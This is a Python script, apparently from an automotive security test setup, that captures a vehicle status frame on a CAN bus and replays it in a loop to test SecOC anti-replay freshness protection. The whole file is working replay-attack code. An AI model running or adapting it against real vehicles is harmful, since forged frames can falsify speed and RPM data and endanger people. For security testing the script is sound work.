import argparse
import time
import can

from config import CHANNEL, INTERFACE, VEHICLE_STATUS_ID


def run(channel=CHANNEL, interface=INTERFACE, delay_s=0.1):
    bus = can.interface.Bus(channel=channel, interface=interface)

    captured_msg = None

    print(f"Waiting to capture a legitimate frame on ID {hex(VEHICLE_STATUS_ID)}...")

    try:
        while captured_msg is None:
            msg = bus.recv(timeout=2.0)

            if msg is None:
                print("[REPLAY] No traffic detected, waiting...")
                continue

            if msg.arbitration_id == VEHICLE_STATUS_ID:
                captured_msg = msg
                freshness = msg.data[3] if len(msg.data) > 3 else 0
                mac_hex = bytes(msg.data[4:8]).hex() if len(msg.data) >= 8 else "none"
                print(f"Captured legitimate frame:")
                print(f"  Data: {msg.data.hex()}")
                print(f"  Freshness: {freshness} | MAC: 0x{mac_hex}")

        print("\nStarting Replay Attack...")
        print("Note: With SecOC freshness protection active on Dashboard ECU,")
        print("replaying this captured frame will be DROPPED as stale replay!\n")

        replayed_count = 0
        while True:
            bus.send(captured_msg)
            replayed_count += 1

            speed = captured_msg.data[0]
            rpm = captured_msg.data[1] | (captured_msg.data[2] << 8)
            freshness = captured_msg.data[3] if len(msg.data) > 3 else 0

            print(f"[{replayed_count}] Replayed Speed={speed} RPM={rpm} Freshness={freshness}")

            time.sleep(delay_s)
    except KeyboardInterrupt:
        print("\nReplay attack stopped.")
    finally:
        bus.shutdown()


if __name__ == '__main__':
    parser = argparse.ArgumentParser(description='CAN Replay Attacker (tests SecOC anti-replay freshness)')
    parser.add_argument('--channel', default=CHANNEL)
    parser.add_argument('--interface', default=INTERFACE)
    parser.add_argument('--delay', type=float, default=0.1)
    args = parser.parse_args()

    run(channel=args.channel, interface=args.interface, delay_s=args.delay)